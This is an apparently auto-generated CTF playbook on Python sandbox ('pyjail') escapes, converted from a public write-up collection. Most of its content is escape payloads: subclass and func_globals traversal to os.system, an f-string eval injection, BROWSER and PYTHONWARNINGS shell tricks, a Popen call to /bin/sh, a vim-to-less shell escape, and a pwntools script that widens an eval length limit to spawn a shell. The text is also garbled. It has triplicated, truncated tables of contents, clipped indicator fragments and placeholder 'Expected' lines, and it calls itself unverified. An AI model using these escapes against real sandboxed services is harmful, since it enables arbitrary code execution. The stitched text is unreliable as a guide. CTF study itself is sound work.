# CTF Misc - Python Jails - Filter'd Length-Limit Re-evaluation (JailCTF 2024 — M=14)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1CE4A33BDA9BC44A`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/pyjails.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/pyjails.md
> License: see source
> Validation: unverified
> Verification: imported
> Category: misc

**Category:** `misc`
**Subcategory:** `pyjail`
**Platform:** ctf-skills
**Difficulty:** 

## Description

# CTF Misc - Python Jails

## Table of Contents
- Identifying Jail Type
- Systematic Enumeration
 - Test Basic Features
 - Test Blocked AST Nodes
 - Brute-Force Function Names
- Oracle-Based Challenges
 - Binary Search
 - Linear Search
- Building Strings Without Concat
- Classic Escape Techniques
 - Via Class Hierarchy
 - Compile Bypass
 - Unicode Bypass
 - Getattr Alternatives
- Walrus Operator Reassignment
 - Octal Escapes
- Magic Comment Escape
- Mastermind-Style Jails
 - Find Input Length
 - Find Characters
 - Find Positions
- Server Communication
- Magic File ReDoS
- Environment Variable RCE
- func_globals to Module Chain Traversal (PlaidCTF 2013)
- Restricted Charset Number Generation (PlaidCTF 2013)
- Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)
- dir() Attribute Lookup Escape Bypassing __class__ Blocklist (InCTF 2018)
- Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)
- Python Name Mangling and Attribute Access (Tokyo Westerns 2017)

## Concept

# CTF Misc - Python Jails

## Table of Contents
- Identifying Jail Type
- Systematic Enumeration
 - Test Basic Features
 - Test Blocked AST Nodes
 - Brute-Force Function Names
- Oracle-Based Challenges
 - Binary Search
 - Linear Search
- Building Strings Without Concat
- Classic Escape Techniques
 - Via Class Hierarchy
 - Compile Bypass
 - Unicode Bypass
 - Getattr Alternatives
- Walrus Operator Reassignment
 - Octal Escapes
- Magic Comment Escape
- Mastermind-Style Jails
 - Find Input Length
 - Find Characters
 - Find Positions
- Server Communication
- Magic File ReDoS
- Environment Variable RCE
- func_globals to Module Chain Traversal (PlaidCTF 2013)
- Restricted Charset Number Generation (PlaidCTF 2013)
- Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)
- dir() Attribute Lookup Escape Bypassing __class__ Blocklist (InCTF 2018)
- Restricted vim Escape via K (man) to

## Objective

Apply the documented Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018) technique when a challenge shows the same pattern.

## Prerequisites

- Other dangerous vars: PYTHONSTARTUP - executed on interactive PYTHONPATH - inject modules PYTHONINSPECT - drop to shell

## Validation Notes

Converted from public write-up; not executed. https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/pyjails.md

## Indicators

- CTF Misc - Python Jails
- pyjail
- Other dangerous vars: PYTHONSTARTUP - executed on interactive PYTHONPATH - inject modules PYTHONINSPECT - drop to shell
- Environment Variable RCE
- (The Boy is Quine): Server asks for a quine (program that prints its own source code), validates it by running in a subprocess, then exec()s it in the main process with different g
- Quine + Context Detection for Code Execution (BearCatCTF 2026)
- (The Brig): Pick exactly 2 characters for your entire expression. Server evaluates eval(long_to_bytes(eval(expr))) — the outer eval runs the decoded Python code.
- Restricted Character Repunit Decomposition (BearCatCTF 2026)
- if the server wraps your input in eval("prefix" + input + "suffix"), use commas to break out of the intended expression and inject additional expressions as tuple elements.
- Python eval() Jail Escape via Tuple Injection (Codegate 2018)
- A config creator uses Python f-strings to render values. Store a payload as one config value, then reference it from another using eval(). Register key "a" with value import("os").
- Python f-string Config Injection via Stored eval (INShAck 2018)
- Access os.system through the func_globals dictionary of a loaded class's method, without importing any modules.
- func globals to Module Chain Traversal (PlaidCTF 2013)
- Generate arbitrary integers using only ~ (bitwise NOT), << (left shift), []<[] (False=0), and {}<[] (True=1) when numeric literals are forbidden.
- Restricted Charset Number Generation (PlaidCTF 2013)
- Three sandbox escape vectors that exploit Python's name visibility model.
- Python Name Mangling and Attribute Access (Tokyo Westerns 2017)
- Store intermediate code fragments across multiple jail submissions by writing to class attributes of subclasses.
- Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)
- (shrine): Sandbox launches a locked-down vim with :shell/:! mapped out and a secure-mode profile. Command-mode escapes are blocked, but normal-mode K (look up keyword under cursor
- Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)
- A sandbox substring-filters literal strings class, bases, subclasses, eval, and import, but dir(obj) is allowed and returns the attribute names as strings. Use dir([]) to look up f
- dir() Attribute Lookup Escape Bypassing class Blocklist (InCTF 2018)
- Server code (M=14):
- Filter'd Length-Limit Re-evaluation (JailCTF 2024 — M=14)

## Tools

Python, python, pycryptodome, dig, strings, file, pwntools

## Phases

### recon: Table of Contents

- Identifying Jail Type
- Systematic Enumeration
 - Test Basic Features
 - Test Blocked AST Nodes
 - Brute-Force Function Names
- Oracle-Based Challenges
 - Binary Search
 - Linear Search
- Building Strings Without Concat
- Classic Escape Techniques
 - Via Class Hierarchy
 - Compile Bypass
 - Unicode Bypass
 - Getattr Alternatives
- Walrus Operator Reassignment
 - Octal Escapes
- Magic Comment Escape
- Mastermind-Style Jails
 - Find Input Length
 - Find Characters
 - Find Positions
- Server Communication
- Magic File ReDoS
- Environment Variable RCE
- func_globals to Module Chain Traversal (PlaidCTF 2013)
- Restricted Charset Number Generation (PlaidCTF 2013)
- Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)
- dir() Attribute Lookup Escape Bypassing __class__ Blocklist (InCTF 2018)
- Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)
- Python Name Mangling and Attribute Access (Tokyo Westerns 2017)
- Decorator-Based Escape (No Call, No Quotes, No Equals)
 - Technique 1: `function.__name__` as String Keys
 - Technique 2: Name Extractor via getset_descriptor
 - Technique 3: Accessing Real Builtins via \_\_loader\_\_
 - Full Exploit Chain
 - …

**Expected:** Produce the intermediate result or answer.

### exploitation: Identifying Jail Type

**Error patterns reveal filtering:**

| Error Pattern | Meaning | Approach |
|---------------|---------|----------|
| `name not allowed: X` | Identifier blacklist | Unicode, hex escapes |
| `unknown function: X` | Function whitelist | Brute-force names |
| `node not allowed: X` | AST filtering | Avoid blocked syntax |
| `binop types must be int/bool` | Type restrictions | Use int operations |

---

**Expected:** Produce the intermediate result or answer.

### exploitation: Test Basic Features

Use the supplied code for Test Basic Features.

```python
tests = [
    ("1+1", "arithmetic"),
    ("True", "booleans"),
    ("'hello'", "string literals"),
    ("'\\x41'", "hex escapes"),
    ("1==1", "comparison"),
]
```

**Expected:** Produce the intermediate result or answer.

### exploitation: Test Blocked AST Nodes

Use the supplied code for Test Blocked AST Nodes.

```python
blocked_tests = [
    ("'a'+'b'", "string concat"),
    ("'ab'[0]", "indexing"),
    ("''.join", "attribute access"),
    ("[1,2]", "lists"),
    ("lambda:1", "lambdas"),
]
```

**Expected:** Produce the intermediate result or answer.

### exploitation: Brute-Force Function Names

---

```python
import string
for c in string.printable:
    result = test(f"{c}(65)")
    if "unknown function" not in result:
        print(f"FOUND: {c}()")
```

**Expected:** Produce the intermediate result or answer.

### exploitation: Oracle-Based Challenges

**Common functions:** `L()`, `Q(i, x)`, `S(guess)`
- `L()` = length of secret
- `Q(i, x)` = compare position i with value x
- `S(guess)` = submit answer

**Expected:** Produce the intermediate result or answer.

### exploitation: Binary Search

Use the supplied code for Binary Search.

```python
def find_char(i):
    lo, hi = 32, 127
    while lo < hi:
        mid = (lo + hi) // 2
        cmp = query(i, mid)
        if cmp == 0:
            return chr(mid)
        elif cmp == -1:  # mid < flag[i]
            lo = mid + 1
        else:
            hi = mid - 1
    return chr(lo)

flag_len = int(test("L()"))
flag = ''.join(find_char(i) for i in range(flag_len))
```

**Expected:** Produce the intermediate result or answer.

### exploitation: Linear Search

---

```python
for i in range(flag_len):
    for c in range(32, 127):
        if query(i, c) == 0:
            flag += chr(c)
            break
```

**Expected:** Produce the intermediate result or answer.

### exploitation: Building Strings Without Concat

---

```python
# Hex escapes
"'\\x66\\x6c\\x61\\x67'"  # => 'flag'

def to_hex_str(s):
    return "'" + ''.join(f'\\x{ord(c):02x}' for c in s) + "'"
```

**Expected:** Produce the intermediate result or answer.

### exploitation: Via Class Hierarchy

Use the supplied code for Via Class Hierarchy.

```python
''.__class__.__mro__[1].__subclasses__()
# Find
```

**Expected:** Produce the intermediate result or answer.

### analysis: Recognize Environment Variable RCE

Other dangerous vars: PYTHONSTARTUP - executed on interactive PYTHONPATH - inject modules PYTHONINSPECT - drop to shell

### exploitation: Environment Variable RCE

Apply the documented environment variable rce technique with challenge-specific parameters and inspect the result.

```bash
PYTHONWARNINGS=ignore::antigravity.Foo::0
BROWSER="/bin/sh -c 'cat /flag' %s"
```

### analysis: Recognize Quine + Context Detection for Code Execution (BearCatCTF 2026)

(The Boy is Quine): Server asks for a quine (program that prints its own source code), validates it by running in a subprocess, then exec()s it in the main process with different globals.

### exploitation: Quine + Context Detection for Code Execution (BearCatCTF 2026)

Apply the documented quine + context detection for code execution (bearcatctf 2026) technique with challenge-specific parameters and inspect the result.

```python
# Context gate: "subprocess" module exists in server globals but not in subprocess
s='s=%r;print(s%%s,end="");__import__("os").system("cat /app/flag.txt")if"subprocess"in globals()else 0';print(s%s,end="");__import__("os").system("cat /app/flag.txt")if"subprocess"in globals()else 0
```

### analysis: Recognize Restricted Character Repunit Decomposition (BearCatCTF 2026)

(The Brig): Pick exactly 2 characters for your entire expression. Server evaluates eval(long_to_bytes(eval(expr))) — the outer eval runs the decoded Python code.

### exploitation: Restricted Character Repunit Decomposition (BearCatCTF 2026)

Apply the documented restricted character repunit decomposition (bearcatctf 2026) technique with challenge-specific parameters and inspect the result.

```python
from Crypto.Util.number import bytes_to_long

target = bytes_to_long(b'eval(input())')  # → 13-byte integer

def repunit(k):
    return (10**k - 1) // 9  # 111...1 with k digits

terms = []
remaining = target
while remaining > 0:
    k = 1
    while repunit(k + 1) <= remaining:
        k += 1
    terms.append('1' * k)
    remaining -= repunit(k)

expr = '+'.join(terms)  # e.g., "111...1+111...1+11+1+1"
# len(expr) ≈ 2561 chars (fits 4096 limit)
```

### analysis: Recognize Python eval() Jail Escape via Tuple Injection (Codegate 2018)

if the server wraps your input in eval("prefix" + input + "suffix"), use commas to break out of the intended expression and inject additional expressions as tuple elements.

### exploitation: Python eval() Jail Escape via Tuple Injection (Codegate 2018)

Apply the documented python eval() jail escape via tuple injection (codegate 2018) technique with challenge-specific parameters and inspect the result.

```python
# Server code: eval("your." + user_input + "()")
# Inject: dig(),eval(eval('raw\x5finput()')),
# Becomes: eval("your.dig(),eval(eval('raw\x5finput()')),()") 
# = tuple of (your.dig(), eval(arbitrary), None)

# Alternative: inject payload via Name variable during registration
# Name = "__import__('os').system('/bin/sh')"
# Input: dig(),eval(name),exit
# eval("your.dig(),eval(name),exit()") -> executes payload from name
```

### analysis: Recognize Python f-string Config Injection via Stored eval (INShAck 2018)

A config creator uses Python f-strings to render values. Store a payload as one config value, then reference it from another using eval(). Register key "a" with value import("os").system("cat flag"), then key "eval(a)" with value "{}".

### exploitation: Python f-string Config Injection via Stored eval (INShAck 2018)

Apply the documented python f-string config injection via stored eval (inshack 2018) technique with challenge-specific parameters and inspect the result.

```python
# Step 1: Store payload as config value
register_key("a", '__import__("os").system("cat flag.txt")')

# Step 2: Create key whose name is eval(a) with empty format placeholder
register_key("eval(a)", "{}")

# Step 3: When config renders f"eval(a) = {value}",
# the f-string evaluates eval(a) in the key position,
# executing the stored payload
show_config()  # triggers f-string rendering -> RCE
```

### analysis: Recognize func globals to Module Chain Traversal (PlaidCTF 2013)

Access os.system through the func_globals dictionary of a loaded class's method, without importing any modules.

### exploitation: func globals to Module Chain Traversal (PlaidCTF 2013)

Apply the documented func globals to module chain traversal (plaidctf 2013) technique with challenge-specific parameters and inspect the result.

```python
# Step 1: Find catch_warnings in subclass list (commonly index 49 or 59)
[x for x in ().__class__.__base__.__subclasses__()
    if x.__name__ == "catch_warnings"][0]

# Step 2: Access func_globals via __init__ or __repr__
g = ().__class__.__base__.__subclasses__()[59].__init__.func_globals
# Python 2: .__init__.im_func.func_globals
# Python 3: .__init__.__globals__

# Step 3: Traverse module chain: warnings → linecache → os
g["linecache"].__dict__["os"].system("cat /flag.txt")

# One-liner:
().__class__.__base__.__subclasses__()[59].__init__.__globals__["linecache"].__dict__["os"].system("id")
```

### analysis: Recognize Restricted Charset Number Generation (PlaidCTF 2013)

Generate arbitrary integers using only ~ (bitwise NOT), << (left shift), []<[] (False=0), and {}<[] (True=1) when numeric literals are forbidden.

### exploitation: Restricted Charset Number Generation (PlaidCTF 2013)

Apply the documented restricted charset number generation (plaidctf 2013) technique with challenge-specific parameters and inspect the result.

```python
def brainfuckize(nb):
    """Convert integer to expression using only ~, <<, <, [], {}"""
    if nb == -2: return "~({}<[])"    # ~True = -2
    if nb == -1: return "~([]<[])"    # ~False = -1
    if nb == 0:  return "([]<[])"     # False = 0
    if nb == 1:  return "({}<[])"     # True = 1
    if nb % 2:   return f"~{brainfuckize(~nb)}"  # Odd: ~(complement)
    return f"({brainfuckize(nb//2)}<<({{}}<[]))"   # Even: half << 1

# brainfuckize(65) → "(~(~([]<[]))<<({}<[]))<<({}<[]))<<({}<[]))<<({}<[]))<<({}<[]))<<({}<[]))"
# Then use: "%c" % 65 → "A"
```

### analysis: Recognize Python Name Mangling and Attribute Access (Tokyo Westerns 2017)

Three sandbox escape vectors that exploit Python's name visibility model.

### exploitation: Python Name Mangling and Attribute Access (Tokyo Westerns 2017)

Apply the documented python name mangling and attribute access (tokyo westerns 2017) technique with challenge-specific parameters and inspect the result.

```python
# Name mangling bypass
getattr(obj, dir(obj)[0])()  # calls _ClassName__method
```

### analysis: Python Name Mangling and Attribute Access (Tokyo Westerns 2017) (implementation 2)

Apply the documented python name mangling and attribute access (tokyo westerns 2017) technique with challenge-specific parameters and inspect the result.

```python
# func_code local variable leak (Python 2)
func.func_code.co_consts  # reveals all string literals in function

# Python 3 equivalent
func.__code__.co_consts
```

### analysis: Python Name Mangling and Attribute Access (Tokyo Westerns 2017) (implementation 3)

Apply the documented python name mangling and attribute access (tokyo westerns 2017) technique with challenge-specific parameters and inspect the result.

```python
# Module docstring access
import target_module
target_module.__doc__  # reads module-level triple-quoted string
```

### analysis: Recognize Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)

Store intermediate code fragments across multiple jail submissions by writing to class attributes of subclasses.

### exploitation: Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)

Apply the documented multi-stage payload with class attribute persistence (plaidctf 2013) technique with challenge-specific parameters and inspect the result.

```python
# Stage 1: Store code fragment on a subclass
().__class__.__base__.__subclasses__()[-2].payload = "import os; os.system('cat /flag.txt')"

# Stage 2 (next submission): Retrieve and execute
exec(().__class__.__base__.__subclasses__()[-2].payload)
```

### analysis: Recognize Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)

(shrine): Sandbox launches a locked-down vim with :shell/:! mapped out and a secure-mode profile. Command-mode escapes are blocked, but normal-mode K (look up keyword under cursor via keywordprg, default man) still works. man internally paginates via less, and less itself has a documented shell-escape: typing !sh from the pager spawns a shell with the user's real privileges.

### exploitation: Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)

Apply the documented restricted vim escape via k (man) to :!sh (tokyowesterns ctf 4th 2018) technique with challenge-specific parameters and inspect the result.

**Expected:** vim file.txt        # restricted vim opens
(cursor on "ls")
K                   # runs `man ls` → pager `less`
!sh                 # less shell-escape → real shell

### analysis: Recognize dir() Attribute Lookup Escape Bypassing class Blocklist (InCTF 2018)

A sandbox substring-filters literal strings class, bases, subclasses, eval, and import, but dir(obj) is allowed and returns the attribute names as strings. Use dir([]) to look up forbidden attribute names by index, then chain getattr calls to reach object.subclasses() without ever typing the blocked literals.

### exploitation: dir() Attribute Lookup Escape Bypassing class Blocklist (InCTF 2018)

Apply the documented dir() attribute lookup escape bypassing class blocklist (inctf 2018) technique with challenge-specific parameters and inspect the result.

```python
# Blacklist: "__class__", "__subclasses__", "eval", "import", "exec"
# Allowed: dir(), getattr(), list literals, integer literals

# Step 1: find the index of "__class__" in dir([])
# dir([]) == ['__add__', '__class__', '__contains__', ...]
i_class = 1
base_attr = 34           # index of "__subclasses__" in dir(getattr([], dir([])[1]))

# Step 2: chain getattr with indexed dir() lookups
cls       = getattr([],  dir([])[i_class])           # list.__class__
base      = getattr(cls, dir(cls)[dir(cls).index("__base__")])   # object
subs      = getattr(base, dir(base)[base_attr])()    # list of all classes

# Step 3: find a useful class — often subprocess.Popen
for klass in subs:
    if "Popen" in getattr(klass, dir(klass)[dir(klass).index("__name__")]):
        break
klass(["/bin/sh", "-c", "cat flag"])
```

### analysis: Recognize Filter'd Length-Limit Re-evaluation (JailCTF 2024 — M=14)

Server code (M=14):

### exploitation: Filter'd Length-Limit Re-evaluation (JailCTF 2024 — M=14)

Apply the documented filter'd length-limit re-evaluation (jailctf 2024 — m=14) technique with challenge-specific parameters and inspect the result.

```python
M = 14  # max input length — tiny

def f(s: str):
    # re-evaluation gate: only eval if normalized length is small
    if len(s) > M:
        return "too long"
    # block import/system/exec/eval at first glance
    if any(w in s for w in ("import", "os", "system", "exec", "eval", "compile")):
        return "blocked"
    return eval(s)  #  — intended as "safe" because M is small

while True:
    print(f(input(">>> ")))
```

### analysis: Filter'd Length-Limit Re-evaluation (JailCTF 2024 — M=14) (implementation 2)

Apply the documented filter'd length-limit re-evaluation (jailctf 2024 — m=14) technique with challenge-specific parameters and inspect the result.

```python
from pwn import *

r = remote("jail.ctf", 1337)

# Stage 1: define shorthand and re-enter f with longer budget
# "i=input;f(i())" — len 12 ≤ 14, sets i=input and immediately re-prompts via f(i())
# Server does eval("i=input;f(i())") -> eval returns result of f(i())
# The inner i() reads the NEXT line from stdin as code
r.sendline(b"i=input;f(i())")  # Stage 1 payload, M=14 passes

# Stage 2: inside f(i()), send "M=99;f(i())" — this runs as eval("M=99;f(i())")
# Now M is 99, and we again trampoline via f(i()) with a larger limit
r.sendline(b"M=99;f(i())")    # Stage 2, re-uses same trick to widen M

# Stage 3: now we have 99 chars — enough for RCE
r.sendline(b"import os;os.system('sh')")
r.interactive()
# Alternative final payloads if import still filtered at stage 3:
#   __import__('os').system('sh')
#   breakpoint()  # unblocked -> pdb -> !import os; os.system('sh')
#   help()        # unblocked -> pager -> !sh
```

## Lessons Learned

- Identify the challenge class before choosing a tool.
- Document the exact command/script that produced the answer.

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/pyjails.md`
- Commit: ``
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/pyjails.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#environment-variable-rce
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#quine-context-detection-for-code-execution-bearcatctf-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#restricted-character-repunit-decomposition-bearcatctf-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#python-eval-jail-escape-via-tuple-injection-codegate-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#python-f-string-config-injection-via-stored-eval-inshack-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#func-globals-to-module-chain-traversal-plaidctf-2013
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#restricted-charset-number-generation-plaidctf-2013
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#python-name-mangling-and-attribute-access-tokyo-westerns-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#multi-stage-payload-with-class-attribute-persistence-plaidctf-2013
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#restricted-vim-escape-via-k-man-to-sh-tokyowesterns-ctf-4th-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#dir-attribute-lookup-escape-bypassing-class-blocklist-inctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-misc/pyjails.md#filterd-length-limit-re-evaluation-jailctf-2024-m14

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
